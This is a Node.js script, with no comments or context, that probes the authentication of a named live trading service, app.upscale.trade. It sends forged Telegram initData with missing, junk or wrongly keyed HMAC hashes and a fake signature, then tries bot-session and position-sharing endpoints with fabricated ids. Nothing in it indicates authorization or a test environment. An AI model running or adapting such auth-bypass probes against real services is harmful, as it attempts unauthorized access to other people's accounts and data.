const crypto=require('crypto');
const B='https://app.upscale.trade/api';
const now=Math.floor(Date.now()/1000);
const user={id:999999001,first_name:'tma',username:'tma_probe',language_code:'en'};
const q={auth_date:String(now),query_id:'AAHprobe',user:JSON.stringify(user)};
const dcs=Object.keys(q).sort().map(k=>k+'='+q[k]).join('\n');
const enc=new URLSearchParams(q).toString();
const h=(key,msg)=>crypto.createHmac('sha256',key).update(msg).digest('hex');
const tgSecret=(tok)=>h(tok,'WebAppData');
const variants=[
 ['v1_nohash', enc],
 ['v2_badhash', enc+'&hash=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef'],
 ['v3_emptykey', enc+'&hash='+h(tgSecret(''),dcs)],
 ['v4_fakekey', enc+'&hash='+h(tgSecret('fake-bot-token'),dcs)],
 ['v5_wrongorder', enc+'&hash='+h('WebAppData',dcs)],
 ['v6_signature_only', enc+'&signature='+Buffer.alloc(64,7).toString('base64')],
];
async function call(tag,m,url,body){
 try{const r=await fetch(url,{method:m,headers:{'user-agent':'Mozilla/5.0','content-type':'application/json'},body:body?JSON.stringify(body):undefined,redirect:'manual'});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,220).replace(/\n/g,' '));try{return JSON.parse(t)}catch(e){return null}}
 catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,140));return null}
}
(async()=>{
 for(const [tag,initData] of variants) await call('tg_'+tag,'POST',B+'/auth/telegram',{initData,language:'en'});
 await call('tg_oauth_junk','POST',B+'/auth/telegram-oauth',{userData:{},metadata:{},language:'en'});
 const ini=await call('bot_init','POST',B+'/auth/telegram-bot/init',{domain:'app.upscale.trade'});
 if(ini&&(ini.sessionId||ini.session_id)) await call('bot_status_real','GET',B+'/auth/telegram-bot/status?sessionId='+(ini.sessionId||ini.session_id));
 await call('bot_status_fake','GET',B+'/auth/telegram-bot/status?sessionId=00000000-0000-0000-0000-000000000000');
 await call('share_pos','POST',B+'/telegram-sharing/position',{positionId:'00000000-0000-0000-0000-000000000002'});
})();
